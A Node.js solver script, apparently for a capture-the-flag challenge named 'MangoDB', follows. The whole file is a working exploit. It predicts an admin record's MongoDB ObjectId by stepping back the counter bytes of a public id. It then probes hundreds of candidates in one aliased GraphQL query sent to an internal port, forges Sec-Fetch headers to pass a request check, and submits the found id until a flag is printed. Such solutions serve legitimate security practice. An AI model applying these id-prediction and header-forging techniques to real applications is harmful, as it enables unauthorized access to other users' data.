#!/usr/bin/env node
// MangoDB local solver.
// Run from a place that can reach both the public app and the internal GraphQL port, e.g.:
//   docker compose exec web node /tmp/mangodb_solve_local.js http://127.0.0.1:3000 http://127.0.0.1:3001/graphql

const http = require('node:http');

const BASE = process.argv[2] || process.env.BASE || 'http://127.0.0.1:3000';
const GQL = process.argv[3] || process.env.GQL || 'http://127.0.0.1:3001/graphql';
let cookie = '';

function objectIdAdd(hex, delta) {
  const b = Buffer.from(hex, 'hex');
  const counter = b.readUIntBE(9, 3);
  const next = (counter + delta + 0x1000000) % 0x1000000;
  b.writeUIntBE(next, 9, 3);
  return b.toString('hex');
}

function candidateAdminIds(publicId) {
  const ids = [];
  // publicId = adminId + innerCount + 1, and innerCount is 100..520.
  for (let inner = 100; inner <= 520; inner++) {
    ids.push(objectIdAdd(publicId, -(inner + 1)));
  }
  return ids;
}

function queryFor(ids) {
  return `query{${ids.map((id, i) => `r${i}:record(id:"${id}"){hit}`).join('\n')}}`;
}

async function api(path, body = {}) {
  const headers = { 'content-type': 'application/json' };
  if (cookie) headers.cookie = cookie;

  const res = await fetch(new URL(path, BASE), {
    method: 'POST',
    headers,
    body: JSON.stringify(body)
  });

  const setCookie = res.headers.get('set-cookie');
  if (setCookie) cookie = setCookie.match(/sid=[^;]+/)?.[0] || cookie;

  const text = await res.text();
  const data = JSON.parse(text || '{}');

  if (!res.ok) {
    throw new Error(`${path} ${res.status}: ${JSON.stringify(data)}`);
  }

  return data;
}

function graphql(query) {
  const url = new URL(GQL);
  const body = new URLSearchParams({ query }).toString();

  return new Promise((resolve, reject) => {
    const req = http.request({
      host: url.hostname,
      port: url.port || 80,
      path: `${url.pathname}${url.search}`,
      method: 'POST',
      headers: {
        Host: url.host,
        Cookie: cookie,
        'Content-Type': 'application/x-www-form-urlencoded',
        'Content-Length': Buffer.byteLength(body),
        'Sec-Fetch-Mode': 'navigate',
        'Sec-Fetch-Dest': 'document'
      }
    }, (res) => {
      let out = '';
      res.setEncoding('utf8');

      res.on('data', (chunk) => {
        out += chunk;
      });

      res.on('end', () => {
        if (res.statusCode < 200 || res.statusCode >= 300) {
          return reject(new Error(`GraphQL ${res.statusCode}: ${out}`));
        }

        try {
          resolve(JSON.parse(out.trim()));
        } catch {
          reject(new Error(`bad GraphQL JSON: ${out}`));
        }
      });
    });

    req.on('error', reject);
    req.end(body);
  });
}

async function main() {
  await api('/api/register', { name: 'whale' });

  for (let round = 1; ; round++) {
    const started = await api('/api/round/start', {});

    if (started.final) {
      console.log(started.final);
      return;
    }

    const publicId = started.publicRecord.id;
    const ids = candidateAdminIds(publicId);
    const result = await graphql(queryFor(ids));

    const hit = Object.entries(result.data || {}).find(([, value]) => value?.hit === true);

    if (!hit) {
      throw new Error(`no GraphQL hit for round ${round}`);
    }

    const index = Number(hit[0].slice(1));
    const adminId = ids[index];

    console.log(`[round ${round}] public=${publicId} admin=${adminId} innerCount=${index + 100}`);

    const submitted = await api('/api/round/submit', { recordId: adminId });

    if (submitted.final) {
      console.log(submitted.final);
      return;
    }
  }
}

main().catch((err) => {
  console.error(err.stack || err);
  process.exit(1);
});
